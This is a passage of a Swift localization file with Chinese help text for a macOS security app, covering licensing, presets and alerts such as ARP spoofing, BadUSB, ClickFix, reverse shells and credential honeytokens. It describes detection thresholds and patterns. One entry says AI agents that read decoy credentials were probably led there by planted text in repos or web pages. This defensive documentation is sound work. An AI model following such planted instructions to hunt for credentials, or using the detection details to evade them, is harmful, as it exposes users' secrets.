                summary: "Pro 版为一次性买断的永久许可证（¥2,980 / $19.99），一个许可证最多可在 2 台 Mac 上使用。许可证令牌经 Ed25519 电子签名并在本机验证，因此激活后可离线运行。",
                details: """
                • Pro 可用功能：菜单中标有「(Pro)」的自动防御（勒索软件诱饵文件检测、XProtect 联动阻断、未知端口自动阻止与开发服务器隔离、ARP 欺骗自动阻断、网关 ARP/NDP 固定、VPN 隧道、BadUSB / USB 存储防护、网页与邮件保护、DNS 威胁防护、链接保护、Bluetooth 自动关闭、ClickFix 防护、自动启动注册监控、Docker 风险检测、重要文件篡改监控、定期日志审计）、实时威胁通知、自主巡查的警告与定期扫描、日志 CSV 导出等。
                • 许可证类型：Pro 永久许可证（2 台）、Team 永久许可证（5 台）。
                • 激活：通过菜单中的「💎 激活 / 购买 Pro 版…」输入许可证密钥（ROAM-XXXX-…）。应用使用内置公钥验证服务器签发的签名令牌，并保存到钥匙串中。
                • 解除设备：从激活界面解除后，会删除本 Mac 上的许可证并释放服务器上的使用名额（即使通信失败，本机端的解除也一定会执行）。
                • 失效时：Pro 专属防护会自动停用，VPN 隧道、端口隔离等也会被解除。
                """,
                recommendation: "如果需要自动隔离、实时防御和自主巡查警告，请考虑 Pro 版。更换 Mac 时，请先在旧 Mac 上解除许可证，再在新 Mac 上激活。"
            ),
            LocalizedEntry(
                id: "feat_protection_presets",
                title: "设置预设(轻量、均衡、标准安全、最高安全)",
                summary: "菜单顶部的“设置预设”可一次切换自动防御的开关和若干检查间隔。这是 Pro 版功能。启用 Pro 后，初始设置为“均衡”，并会提议一次“标准安全”。",
                details: """
                • 四种设置：“轻量”将常驻资源占用降到最低，保留基本检测。“均衡”在资源占用与安全性之间取得平衡，与出厂默认值几乎相同(唯一区别是主目录中自动启动文件的扫描间隔为 300 秒，而不是 60 秒)。“标准安全”是不考虑资源占用的标准设置，包含进程执行记录、文件打开进程记录、ClickFix 自动隔离和较短的检查间隔。“最高安全”会开启所有可以设置的保护，包括会增加误报、导致工作中断或向外通信的项目。
                • 免费版：菜单显示“设置预设 (Pro)…”，点击后打开许可证窗口，不会更改任何设置。
                • 新安装的 Mac：启用 Pro 后的设置为“均衡”。已在使用 Pro 的 Mac 更新后数值不变(菜单显示“默认设置”)。
                • 启用 Pro 后会提议一次“标准安全”(“应用标准安全”或“保持均衡”)。变更项目的列表与选择预设时的确认相同。不会提议“最高安全”，只有您在菜单中亲自选择时才会应用。移除许可证后重新添加，或许可证过期后重新认证，不会再次提议。
                • 写入之前，只会出现一次列出变更项目的确认，不会出现各个防护的单独确认。“最高安全”的确认会逐行列出会增加误报、导致工作中断、向外通信或隔离网络的项目。
                • 撤销：子菜单中的“撤销应用……”会把最近一次应用恢复为应用之前的值(只能撤销一次，不能回到更早的一次)。
                • 只要手动更改了一项，菜单就会显示“自定义”。
                • 预设不会更改的内容：网络信任设置(已登记的网络、外出时的保护级别、手动指定)、允许列表、监视文件夹、SSH 阈值、VPN、Sensor 配对和事件转发。完全磁盘访问等权限无法通过预设授予，缺少的内容会在应用后列出。
                • 隔离(Air-Gap)期间不会应用。请先通过菜单中的“解除 Air-Gap 隔离”解除。
                • MCP：`get_guard_status` 中的 `preset` 可读取当前预设(`selected`、`matches`、`lockedByLicense`、`differsFromSelected`)。MCP 无法更改。
                """,
                recommendation: "想节省资源选“轻量”，日常使用选“均衡”，想加强检测选“标准安全”。选择“最高安全”前，请逐行阅读确认内容。"
            ),
        ]
    }

    // MARK: - Alerts: network, devices, links

    private static func alertsZhHansNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_arp_spoofing",
                title: "⚠️ ARP 欺骗 (中间人攻击) 警报",
                summary: "在同一网络中检测到有设备冒充路由器（网关）企图窃听或篡改通信的迹象时发出的警告。",
                details: """
                • 触发原因：攻击者发送伪造的 ARP 应答，将您的通信引导经由其自身（中间人攻击）。通过检测网关 IP 地址不变而 MAC 地址突然改变来识别。路由器重启或 Mesh Wi-Fi 切换时也可能触发。
                • 自动防御：在最大锁定状态下且「检测到 ARP 欺骗（网络冒充）时自动阻止 (Pro)」已启用时，立即执行气隙隔离。在其他级别下仅发出通知，并在菜单中显示「检测到 ARP 欺骗 — 立即全部断网」。
                """,
                recommendation: """
                1. 请立即停止在此网络上输入密码、进行支付或处理工作通信。
                2. 如果是公共 Wi-Fi 等不熟悉的环境，请选择菜单中的「立即全部断网」，或断开 Wi-Fi。
                3. 如需使用互联网，请切换到网络共享（热点）或 VPN 隧道等安全线路。
                4. 仅在确认是误报（如刚重启家中路由器）的情况下，才可继续使用。
                """
            ),
            LocalizedEntry(
                id: "alert_evil_twin_ssid",
                title: "⚠️ 检测到疑似仿冒 (Evil Twin) 的 Wi-Fi 网络",
                summary: "当前连接的 Wi-Fi 名称（SSID）与以往连接过的网络名称极为相似时发出的警告。可能是恶意的伪造接入点（Evil Twin）。",
                details: """
                • 触发原因：攻击者设置仅将正规网络名称改动 1～2 个字符的伪造接入点来诱骗用户。网络历史学习（feat_network_history_guard）会根据与已学习名称的编辑距离以及网关设备的差异进行判定。
                • 抑制误报：对于较短的名称，或由同一网关设备广播的其他名称 SSID，不会发出警告。
                • 自动防御：仅通知。该网络将作为未注册网络应用外出默认保护的级别。
                """,
                recommendation: """
                1. 请勿在此 Wi-Fi 上登录或输入个人信息。
                2. 请通过店铺或办公室的公告等确认正规的网络名称，如不一致请断开连接。
                3. 如需继续使用，请连接 VPN 隧道。
                """
            ),
            LocalizedEntry(
                id: "alert_unencrypted_wifi",
                title: "⚠️ 已连接到未加密的公开 Wi-Fi",
                summary: "连接到没有密码或加密（WPA2 / WPA3）的开放 Wi-Fi，或使用旧式 WEP 方式的网络时发出的警告。",
                details: """
                • 触发原因：无线链路未加密，周围任何人都可以截获通信。
                • 自动防御：如果是未注册网络，外出默认保护（初始值：最大锁定）会阻止入站连接和共享服务。
                """,
                recommendation: """
                1. 如有可能，请连接 VPN 隧道，或切换到网络共享（热点）等可信线路。
                2. 请避免在非 HTTPS 网站上登录或输入个人信息。
                3. 请在菜单中确认保护级别为最大锁定。
                """
            ),
            LocalizedEntry(
                id: "alert_port_anomaly",
                title: "🚨 已自动阻止未知的监听端口",
                summary: "检测到此前未对外公开的程序在 0.0.0.0 上向外部局域网公开端口，并已自动阻止外部访问时发出的通知（阻止失败时会显示「阻止失败」）。",
                details: """
                • 触发原因：启动开发服务器（Next.js、Vite、Python、Docker），首次启动 LocalSend、Syncthing 等局域网接收类应用，或后门、非法应用开始监听。
                • 自动防御：通过 pf 仅阻止来自外部的访问（Mac 本机和 localhost 仍可使用）。macOS 标准系统守护进程不在范围内。
                """,
                recommendation: """
                1. 请确认是否认识通知中显示的进程名称、PID 和端口号（也可以在菜单「外部公开端口」中查看）。
                2. 如果是自己启动的服务器或局域网接收类应用，请通过通知中的「允许」按钮或端口诊断界面允许。之后将永久允许。
                3. 将开发服务器绑定到 `127.0.0.1` 重新启动更为安全。
                4. 如果没有印象，请保持阻止状态并结束该进程，然后运行综合诊断和病毒扫描。
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_database",
                title: "🚨 未经身份验证的数据库服务正在对外公开",
                summary: "检测到 Redis、MongoDB、Memcached、Elasticsearch 等默认常无认证的服务，在未受防火墙保护的状态下向外部局域网公开时发出的警告。",
                details: """
                • 触发原因：数据库或后端服务在 0.0.0.0 上启动，且当前保护级别允许入站连接。同一网络中的任何人都可能读写数据。
                • 自动防御：发出通知（Pro）。同一端口不会重复通知。
                """,
                recommendation: """
                1. 请在服务配置中将监听地址改为 `127.0.0.1`，或启用身份验证。
                2. 如果无法立即处理，请在菜单「外部公开端口」中打开目标端口，并执行「🛡️ 端口安全漏洞诊断…」→「执行外部隔离」。
                3. 在公共网络上请将保护级别设为最大锁定。
                """
            ),
            LocalizedEntry(
                id: "alert_unapproved_keyboard",
                title: "⚠️ 检测到未授权键盘 / BadUSB 连接",
                summary: "当连接了不在允许列表中的新 USB 键盘（或改装 USB 线缆等伪装成键盘的设备），并在批准前拦截其按键输入时显示的通知和批准窗口。",
                details: """
                • 触发原因：连接了新的外接键盘或扩展坞，或连接了 Rubber Ducky 等按键注入设备。
                • 自动防御：仅拦截该设备的按键输入（其他键盘仍可使用）。通过「⚠️ 检测到未知 USB 设备 / 键盘」窗口请求批准。
                """,
                recommendation: """
                1. 如果是自己连接的可信键盘，请点击「信任并允许」。该键盘将加入允许列表，输入随即生效。
                2. 如果没有印象，或在未连接任何设备时出现此提示，请点击「拒绝并保持拦截」，并拔下设备。
                """
            ),
            LocalizedEntry(
                id: "alert_scripted_keyboard",
                title: "🚨 该键盘显示出自动化(脚本)输入的迹象",
                summary: "检测到等待批准的键盘以人类不可能达到的快速且均匀的间隔发送按键输入时发出的警告。很可能是自动脚本进行的命令注入（BadUSB 攻击）。",
                details: """
                • 触发原因：Rubber Ducky、Flipper Zero、Arduino / Digispark 等设备试图高速输入预置的命令。通过按键时序分析（5 次以上输入且平均不超过 12ms，或平均不超过 45ms 且均匀）进行判定。
                • 自动防御：该设备的按键输入在批准前就已被拦截，并未到达 Mac。此警告是为判断提供额外依据。
                """,
                recommendation: """
                1. 请务必在批准窗口中选择「拒绝并保持拦截」。
                2. 请立即拔下设备并确认其来源（如捡到的 U 盘、别人送的线缆等）。
                3. 为保险起见，请运行综合诊断并检查自动启动注册。
                """
            ),
            LocalizedEntry(
                id: "alert_untrusted_usb",
                title: "🔒 已将 USB 存储设备以只读方式挂载 / 🔌 已弹出未获允许的 USB 存储设备",
                summary: "当连接了不在允许列表中的 U 盘或外部存储设备，因系统扩展未运行而以只读方式挂载并请求批准，或已将其弹出时发出的通知。",
                details: """
                • 触发原因：连接了未注册的存储设备。用于防止非法外传数据或带入恶意文件。
                • 自动防御：显示「是否允许 USB 存储设备“…”？」对话框，在您回答之前不会挂载（系统扩展未运行时，以只读方式重新挂载）。选择「退出」后会弹出设备并发出「已弹出未获允许的 USB 存储设备」通知。
                """,
                recommendation: """
                1. 如果是您自己的设备，请选择「允许读写」或「以只读方式允许」。该设备将加入允许列表，下次起自动应用。
                2. 如果没有印象，请选择「退出」。
                3. 之后可以在菜单「USB / BadUSB 防护设置…」中更改允许列表。
                """
            ),
            LocalizedEntry(
                id: "alert_malware_usb",
                title: "🚨 在 USB 存储设备上检测到恶意软件",
                summary: "在以读写方式连接 USB 存储设备之前的 ClamAV 扫描中发现感染文件时发出的警告。",
                details: """
                • 触发原因：U 盘中存在感染文件。
                • 自动防御：立即弹出该卷，防止感染 Mac 本机。
                """,
                recommendation: """
                1. 请在其他安全环境中格式化该 U 盘，或清除恶意软件后再使用。
                2. 请运行 ClamAV 的快速扫描或指定文件夹扫描，确认 Mac 本机未被感染。
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_blocked",
                title: "🛑 链接保护：已阻止连接",
                summary: "链接保护自动阻止了对疑似诈骗或钓鱼网站（收录于威胁情报源，或属于品牌同形异义字仿冒）的连接时发出的通知。",
                details: """
                • 触发原因：邮件或社交媒体中的链接、广告、应用内通信等试图连接已知的诈骗域名。
                • 自动防御：系统扩展丢弃该通信，或通过 hosts 回退将域名解析为 0.0.0.0。与使用何种浏览器或应用无关。
                """,
                recommendation: """
                1. 如果没有印象，则无需任何操作。请勿在该页面上输入信息。
                2. 如果工作中使用的正规网站被误拦截，请通过通知中的「本次允许（5 分钟）」临时允许。
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_warn_hold",
                title: "⚠️ 链接保护：连接已暂停",
                summary: "在警告模式下，暂停对疑似品牌仿冒或诈骗网站的连接，并询问是否允许时显示的通知和最前端面板。",
                details: """
                • 触发原因：连接到属于警告对象的域名（子域名仿冒、高风险 TLD 等）。
                • 自动防御：暂停通信并等待回答。若约 8 秒内未回答，则阻断连接（故障关闭）。阻断结果不会缓存，因此下次访问时会再次确认。已回答的结果会被记住。
                """,
                recommendation: """
                1. 如果是您自己打算打开的可信网站，请选择「允许」。
                2. 如果没有印象或无法判断，请选择「阻止」，或直接等待（将自动阻断）。
                3. 如果被误阻断，重新加载页面后会再次显示确认。
                """
            ),
            LocalizedEntry(
                id: "alert_dangerous_url",
                title: "🛑 疑似危险链接或钓鱼诈骗（链接安全性诊断）",
                summary: "链接安全性诊断（或 `audit_url_safety`）判定 URL 含有同形异义字仿冒、伪装子域名、高风险 TLD 等危险因素时的显示内容。",
                details: """
                • 判定项目：同形异义字（Punycode）、冒充大型企业的子域名、钓鱼中常用的 TLD、明文 HTTP、直接使用 IP 地址等。
                • 评分：低于 50 分为「危险」，50～79 分为「注意」。
                """,
                recommendation: """
                1. 请勿打开该链接。
                2. 请删除该消息，必要时向公司的安全负责人报告。
                """
            ),
            LocalizedEntry(
                id: "alert_helper_disconnected",
                title: "⚠️ 辅助程序未连接",
                summary: "无法与特权辅助程序（RoamSwitchHelper）建立 XPC 通信时发出的警告。",
                details: """
                • 触发原因：未在「登录项与扩展」中批准后台运行，macOS 更新后辅助程序停止运行，或应用位于「应用程序」文件夹之外（下载文件夹或磁盘映像内）。
                • 影响：无法执行切换保护级别、气隙隔离、DNS 设置、重要文件监控等需要 root 权限的操作。
                """,
                recommendation: """
                1. 选择菜单中的「⚠️ 批准助手…」，将打开批准步骤界面。
                2. 请在「系统设置」→「通用」→「登录项与扩展」的「允许在后台运行」中打开 RoamSwitchHelper。
                3. 请确认 RoamSwitch 位于「应用程序」文件夹中。
                4. 如果仍未改善，请尝试 faq_helper_troubleshooting 中的步骤。
                """
            ),
            LocalizedEntry(
                id: "alert_score_drop",
                title: "⚠️ Mac 安全性下降警告",
                summary: "在自主巡查的定期诊断中，安全评分低于 80 分，或有 4 个以上项目不合格时发出的通知（Pro）。",
                details: """
                • 触发原因：FileVault 或防火墙被禁用、公开了危险端口、防护功能停止等设置或环境的变化。
                • 判定标准：评分低于 80 分，或不合格项目达到 4 个以上。
                • 通知频率：状态不变期间，不会在每次启动或每 4 小时的诊断时重复通知。出现新的不合格项目、评分低于上次通知时，或每天一次时才会通知。状态恢复后重新计算。
                """,
                recommendation: """
                1. 请通过菜单中的「📊 打开综合诊断报告…」（或 MCP 的 `get_security_report`）查看内容。
                2. 请按照显示的改进步骤，依次处理带有 ⚠️ 的项目。
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_software",
                title: "⚠️ 易被利用且尚未修复的漏洞",
                summary: "诊断项目「易被利用的漏洞 (已安装的软件)」新变为不合格时，以及相同状态持续满一天时发出的通知（通知为 Pro；Free 版会留在通知历史中）。",
                details: """
                • 触发原因：通过 Homebrew 安装的软件包或 PHP 中，仍有 CISA 已确认被利用 (KEV) 的漏洞，或 EPSS 达 90% 以上的漏洞，且版本在受影响范围内。
                • 检查间隔：每小时一次。出现新漏洞时，以及相同漏洞持续存在时（每天一次）发出。
                """,
                recommendation: """
                1. 请在菜单的「📊 打开综合诊断报告…」（或 MCP 的 `get_security_report`）的「易被利用的漏洞 (已安装的软件)」中确认通知里的名称。
                2. 通过 Homebrew 安装的软件，请在终端运行 `brew upgrade` 更新。不是通过 Homebrew 安装的 PHP，请重新安装。
                """
            ),
        ]
    }

    // MARK: - Alerts: malware, containment, audit

    private static func alertsZhHansMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_quarantined_download",
                title: "🚨 已隔离危险的下载文件",
                summary: "在从浏览器、邮件、聊天应用保存的文件中检测到威胁，并已将其隔离到隔离区时发出的警告（移动失败时会显示「隔离失败」）。",
                details: """
                • 触发原因：下载的文件中含有恶意软件、木马、反向 Shell 等。
                • 自动防御：移动到 `~/Library/Application Support/RoamSwitch/Quarantine/`，使其处于无法执行的状态。如果由静态特征检测到而 ClamAV 未匹配，通知中会注明可能是误报。
                """,
                recommendation: """
                1. 如果隔离成功，该文件已处于无法执行的状态。
                2. 请打开「📦 管理隔离文件…」，如果没有印象，请选择「彻底删除」。
                3. 仅在确定是误报时，才使用「还原」或「排除并还原」。
                4. 如果显示「隔离失败」，请手动删除通知中显示路径下的文件。
                """
            ),
            LocalizedEntry(
                id: "alert_eicar_test_signature",
                title: "🧪 检测到 EICAR 测试签名（无害）— 仅记录到通知历史",
                summary: "检测到用于验证防病毒软件运行的无害 EICAR 测试文件时的处理方式。由于并非真正的威胁，不会显示通知横幅，也不会隔离或阻止，仅记录到通知历史中。",
                details: """
                • 适用范围：无论是由网页与邮件保护、ClamAV 的快速扫描 / 指定文件夹扫描，还是自主巡查的定期扫描检测到，处理方式都相同。
                • 行为：文件保持原样。会在「🔔 通知历史…」中记录为「检测到 EICAR 测试签名（无害）」。
                • 原因：如果对非威胁内容显示警告横幅，真正重要的警告就会被淹没。
                """,
                recommendation: """
                1. 无需任何处理。如果是出于测试目的放置的文件，确认后请将其删除。
                2. 可以通过通知历史中是否有记录来确认扫描是否正常工作。
                """
            ),
            LocalizedEntry(
                id: "alert_pickle_model",
                title: "⚠️ 检测到 Pickle 格式 AI 模型下载",
                summary: "下载了 `.pkl` / `.pickle` / `.pt` 格式的 AI 模型文件时发出的警告。Pickle 格式仅加载就能执行任意代码，需要特别注意。",
                details: """
                • 触发原因：从 HuggingFace、Civitai 等保存了模型文件。
                • 自动防御：仅警告（不隔离文件）。
                """,
                recommendation: """
                1. 除了来自可信官方发布渠道的模型外，请勿加载。
                2. 如有可能，请使用同一模型的 `.safetensors` 或 `.gguf` 格式版本。
                """
            ),
            LocalizedEntry(
                id: "alert_ransomware_activity",
                title: "🚨【紧急自动防护触发】已拦截勒索软件活动",
                summary: "检测到诱饵（金丝雀）文件被篡改、删除或重命名，并触发了气隙隔离、拒绝来自外部的共享连接和可疑进程暂停时显示的紧急通知和弹窗。",
                details: """
                • 触发原因：勒索软件等试图加密或破坏用户文件夹中文件的进程活动（或执行了模拟测试）。
                • 自动防御：阻断所有收发＋关闭 Wi-Fi 无线，拒绝来自外部的 SMB / 屏幕共享连接，暂停可疑进程（SIGSTOP）。紧急弹窗中会显示阻断是否成功、可疑进程以及可能受影响的文件。隔离期间远程登录（SSH）不会停止，由 pf 的全面阻断丢弃来自其他设备的连接。
                • “检测到类似勒索软件的写入，已隔离网络”（确认切断之前为“检测到疑似勒索软件的活动”）通知（由熵分析等检查写入模式的规则触发）：在此版本中，这些规则不会停止任何进程。只会断开网络并发出通知，因此写入文件的进程可能仍在运行。上述暂停适用于诱饵文件检测。
                """,
                recommendation: """
                1. 请保存正在编辑的文件，并退出所有可疑应用。
                2. 请在活动监视器中查看 CPU 或磁盘写入急剧增加的进程，如果没有印象请强制退出。
                3. 请检查可能受影响的文件，以及 Time Machine 等备份。
                4. 确认安全后，请在紧急弹窗中解除隔离（将恢复网络、恢复已暂停的进程并重新生成诱饵文件）。
                """
            ),
            LocalizedEntry(
                id: "alert_runtime_threat_airgap",
                title: "🚨 XProtect 检测到恶意软件 — 已自动断网",
                summary: "Apple 内置的 XProtect / XProtect Remediator 检测到恶意软件（判定为恶意），并由 XProtect 联动的自动阻断触发气隙隔离时显示的紧急弹窗和通知。",
                details: """
                • 触发原因：下载或执行的文件被 Apple 的恶意软件检测引擎判定为恶意。
                • 自动防御：阻断所有收发、关闭 Wi-Fi 无线，并切断已建立的连接。XProtect 检测属于高置信度，因此不会在 10 分钟后自动恢复：完全阻断最长 1 小时后转入降级模式（阻止新的对外连接），直到您解除。会记录检测到的进程、类别以及 Apple 的检测消息。
                """,
                recommendation: """
                1. 请检查刚刚下载或执行的文件和应用，并将其删除。
                2. 请运行 ClamAV 扫描和综合诊断，并确认自动启动注册（LaunchAgent）中没有可疑项目。
                3. 确认安全后，请在紧急弹窗中解除隔离。
                4. 也可以通过 MCP 的 `get_runtime_threat_status` 查看状态。
                """
            ),
            LocalizedEntry(
                id: "alert_gatekeeper_block",
                title: "🛡️ Gatekeeper 已阻止未签名应用运行",
                summary: "macOS 的 Gatekeeper 阻止了未经签名或公证的应用启动的日志记录。不会发出通知，只保留在通知历史中（每次运行开发工具都会出现，且无法从内容判断）。不会自动阻断网络。",
                details: """
                • 触发原因：试图打开从互联网获取的未签名应用，或自己构建的开发中应用。
                • 自动防御：无（仅保留在通知历史中）。XProtect 联动的自动阻断仅在 XProtect 实际检测到恶意软件时才会触发。
                """,
                recommendation: """
                1. 如果是自己构建的应用等有印象的情况，则无需处理。
                2. 如果没有印象，请通过「检查文件/应用安全性…」确认签名发行者，若可疑请将其删除。
                """
            ),
            LocalizedEntry(
                id: "alert_clickfix_command",
                title: "🚨 检测到可疑命令执行 / ⚠️ 剪贴板中检测到可疑命令",
                summary: "检测到在终端中执行了（通过 Shell 历史记录检测）或复制到剪贴板中的命令符合 ClickFix 手法时发出的警告。",
                details: """
                • 触发原因：被伪造的 CAPTCHA 或「要修复问题，请运行此命令」之类的伪造错误页面诱导。检测对象为反向 Shell 的典型命令，以及将 Base64 解码后直接传给 Shell / osascript 的模式。
                • 自动防御（终端执行时·Pro·默认关闭）：气隙隔离（不关闭 Wi-Fi 无线，最多 10 分钟后自动恢复）。但如果命令中的 URL 与 rustup、Docker、Homebrew、uv(astral)、deno、bun、nvm 等已知官方安装程序一致，则只发送提示性通知而不断网。
                • 自动防御（复制时·默认开启）：立即删除剪贴板中的内容。
                """,
                recommendation: """
                1. 如果只是复制了命令，请关闭该网页。请勿粘贴或执行。
                2. 如果已经执行，请确认钥匙串（Keychain）、浏览器中保存的密码和加密货币钱包是否安全，并从另一台安全的设备上更改重要密码。
                3. 请确认自动启动注册（LaunchAgent / Daemon）中没有可疑项目，并运行 ClamAV 扫描。
                """
            ),
            LocalizedEntry(
                id: "alert_new_persistence_item",
                title: "🚨 检测到新的自动启动注册",
                summary: "注册了新的 LaunchAgent / LaunchDaemon，且其内容被判定为可疑（直接启动脚本解释器、签名无效等）时发出的警告。",
                details: """
                • 触发原因：信息窃取类恶意软件等为了在重启后继续运行而进行的注册，或应用安装程序进行的注册。
                • 自动防御：仅通知（无法阻止注册本身）。通知中会显示注册文件（plist）的路径和判定理由。
                """,
                recommendation: """
                1. 请确认刚才是否自己安装了应用。如果有印象，则无需处理。
                2. 如果没有印象，请删除通知中显示的 plist 文件，以及该 plist 所启动的脚本或应用。
                3. 删除后请重启 Mac，并运行 ClamAV 扫描。
                """
            ),
            LocalizedEntry(
                id: "alert_new_startup_script",
                title: "🚨 在会自动运行的位置检测到可疑内容",
                summary: "当 shell 启动文件（如 `.zshrc`）、`~/.ssh/rc`、定期脚本、git 钩子或文件夹操作脚本中出现可疑行，或设置了可疑的登录/退出钩子时的警告。",
                details: """
                • 原因：窃密类恶意软件等写入，以便每次登录或开机都自动运行；或者是您自己或您使用的工具编辑了该文件。
                • 自动防御：仅通知（无法阻止写入本身）。通知中显示文件路径、可疑行和判定原因。
                """,
                recommendation: """
                1. 请确认您刚才是否自己编辑了该文件或安装了工具。如果是，则无需处理。
                2. 如果没有印象，请删除通知中显示的那一行。如果是登录/退出钩子，请移除钩子设置本身。
                3. 同时删除该行所调用的程序，重启 Mac，并运行 ClamAV 扫描。
                """
            ),
            LocalizedEntry(
                id: "alert_reverse_shell",
                title: "🐚 检测到疑似反向Shell",
                summary: "Shell或解释器的输入输出连到了与外部服务器的连接上。攻击者可能正在远程操控这台Mac。",
                details: """
                • 通知内容：程序路径和PID、对端地址、父进程和命令行。
                • 常见原因：恶意软件包的安装脚本、被假错误页面诱导粘贴的ClickFix命令、被误导的AI智能体所执行的命令等。把Shell交给外部服务器的正规远程控制工具也会触发。
                • 自动处理：仅通知。不会停止进程，也不会停止网络。
                """,
                recommendation: """
                1. 查看通知中的路径、父进程和命令，确认是否是自己的操作。
                2. 如果没有印象，请关闭Wi-Fi或拔掉网线，然后结束该进程。
                3. 查明启动来源（父进程、之前执行的命令、进程执行记录器的记录 = feat_exec_recorder），并更改可能泄露的凭据。
                4. 如果是认识的用法，请通过菜单“将最近的反向Shell检测加入允许列表…”加以允许。
                """
            ),
            LocalizedEntry(
                id: "alert_network_settings_changed",
                title: "🌐 网络设置与之前不同",
                summary: "所连网络分发的DNS服务器、路由器或代理自动配置（PAC）与同一网络之前的状态不同。可能存在伪造的DHCP服务器或WPAD中间人攻击。",
                details: """
                • 通知内容：网络名称，以及以前没见过的DNS服务器、路由器或PAC主机，或WPAD被开启。
                • 服务的已保存设置中新增了 DNS 服务器（会显示服务名称）：它由你、管理员或某个程序通过 `networksetup -setdnsservers` 或“网络”面板写入，无法判断是哪一个。如果不是你做的，请在系统设置的“网络”中把 DNS 服务器改回去。
                • 无害原因的例子：更换路由器、更换运营商或修改设置；公司或学校网络的管理员更改了设置。
                • 自动处理：仅通知。不会修改设置，也不会阻断通信。相同内容的通知只发送一次。
                """,
                recommendation: """
                1. 如果知道自己更换过路由器或运营商，请通过菜单“将网络设置的基准更新为当前状态…”接受。
                2. 如果没有印象，请停止使用该网络，切换到移动网络等可信连接。
                3. 如果WPAD被开启，请在“系统设置 > 网络 > 当前连接 > 详细信息 > 代理”中关闭“自动发现代理”。
                """
            ),
            LocalizedEntry(
                id: "alert_docker_risk",
                title: "⚠️ 检测到有风险的 Docker 容器配置",
                summary: "告知新启动了以 `--privileged` 启动的容器，或挂载了 `docker.sock` 的容器的通知。",
                details: """
                • 触发原因：特权模式容器或挂载 Docker 套接字的容器能够从容器内操作主机，存在容器逃逸风险。
                • 自动防御：无（仅通知）。
                """,
                recommendation: """
                1. 如果是有意为之的配置（如监控代理等），则无需处理。
                2. 如果没有印象，请通过 `docker ps` 和 `docker inspect` 检查相应容器，并将其停止。
                """
            ),
            LocalizedEntry(
                id: "alert_critical_file_tampering",
                title: "🚨 检测到重要系统文件被篡改",
                summary: "检测到 sudoers、SSH 配置、PAM、hosts、root 的 authorized_keys 等重要文件被修改、删除或新增时发出的警告。",
                details: """
                • 触发原因：管理员修改配置（`sudo visudo`、编辑 SSH 配置等）、软件进行的修改，或攻击者进行权限提升、设置后门。
                • 自动防御：仅通知。不会自动将修改后的状态视为正规状态。
                • 相关警告：「重要文件篡改检测未正常运行」表示无法连接特权辅助程序，扫描持续失败。
                • SSH 线索：通知会附上同一时间段（自变更前 30 分钟起）通过 SSH 登录的会话（来源、账户、认证方式、是否仍在连接）。这只是时间重合带来的线索，无法确定是否是该会话改动了文件（本 Mac 不会记录是哪个进程写入的）。没有发现 SSH 登录时，也会如实写明。
                """,
                recommendation: """
                1. 请确认通知中显示的文件是否由您本人或管理员修改。
                2. 如果没有印象，请检查 `/etc/sudoers` 中的 `NOPASSWD` 设置以及 `authorized_keys` 中的未知密钥等，并将其删除。
                3. 请更改管理员密码，并运行综合诊断。
                """
            ),
            LocalizedEntry(
                id: "alert_log_audit_anomaly",
                title: "🔔 日志审计：检测到可判断种类的日志",
                summary: "定期日志审计发现种类和处理方式都明确的日志（例如认证失败和权限变更）时发送的通知。标题会显示种类和数量。",
                details: """
                • 发生原因：按种类写在通知的“原因”一行中（例如 sudo 密码错误、SSH 登录被拒绝、Gatekeeper 拦截）。
                • 通知内容：结论、处理方式、原因、相关进程及其签名、首次出现时间、同类日志过去的频率、确认命令。严重程度按种类固定。
                • 自动防御：无（仅通知）。
                """,
                recommendation: """
                1. 如果是您自己的操作（自己的 sudo、自己的登录失败），无需处理。
                2. 如果没有印象，请按通知中的“处理”操作，并用“确认”命令查看对应的日志行。
                3. 如果难以判断，可以使用「复制供 AI 咨询的材料」向 AI 助手咨询。
                """
            ),
            LocalizedEntry(
                id: "alert_secret_in_clipboard",
                title: "🔑 剪贴板中检测到机密密钥",
                summary: "告知 OpenAI、Anthropic、GitHub、AWS 等的 API 密钥或私钥已被复制到剪贴板的通知。",
                details: """
                • 触发原因：复制了 API 密钥、令牌或私钥。
                • 自动防御：仅通知（不会清空剪贴板）。
                """,
                recommendation: """
                1. 请注意不要误粘贴到网站或 AI 聊天中。
                2. 使用完毕后，请复制其他文本进行覆盖。
                3. 如果不慎分享，请立即在各服务的管理界面中吊销并重新签发密钥。
                """
            ),
            LocalizedEntry(
                id: "alert_honeytoken_access",
                title: "🍯 检测到凭据蜜罐令牌被访问",
                summary: "提示 RoamSwitch 放置的伪造凭据文件(例如 ~/.aws/credentials)被读取。",
                details: """
                • 通知显示的信息:被读取的伪造文件路径、访问它的程序(路径和 PID)、其父进程,以及命令(密钥等机密已被遮盖)。
                • 无法确定访问者时:通知会如实说明,并显示已检查的内容(打开该文件的进程、进程执行记录)。读取文件的进程往往已经退出;若已开启进程执行记录,会列出同一时刻启动的命令(它们不一定读取了该文件)。若已开启“打开文件的进程记录”（在“进程执行记录”窗口中），会直接列出读取文件的进程本身（PID、父进程、命令、签名），不再列出同一时刻启动的命令这类推测；若已关闭、因负载暂停或尚未开始，通知中会写明。
                • 自动防御:仅通知和记录(会追加放置相关的伪造文件;不会切断网络)。
                • AI 代理读取时：读取的进程或其祖先（最多往上 8 代）是 AI 代理（claude、codex、gemini、opencode、aider、goose、cursor-agent、openclaw、qwen、crush）时，通知会写出代理的名称和 PID。原因多半是代理读取的仓库、网页或 issue 中含有让它寻找凭据的文字。通知会提示检查交给代理的指示以及让它读取的内容。
                """,
                recommendation: """
                1. 查看访问者的路径和命令,确认是不是您自己执行的。
                2. 若没有印象,请检查该程序的位置和签名,停止它,并吊销、重新签发相关凭据(AWS 密钥、SSH 密钥、Docker 认证等)。
                3. 若不知道访问者是谁,请开启进程执行记录;此后通知中会列出同一时刻启动的命令(feat_exec_recorder)。想直接知道是哪个进程读取的，请在同一窗口中同时开启“打开文件的进程记录”。
                """
            ),
            LocalizedEntry(
                id: "alert_airgap_failed",
                title: "🚨 自动断网失败",
                summary: "因勒索软件、ARP 欺骗、XProtect 检测、ClickFix 等尝试紧急断网，但未能通过 pf 应用全面阻断时发出的紧急警告。",
                details: """
                • 触发原因：特权辅助程序无响应（未批准、已停止、超时）等。重试 3 次仍失败时显示。
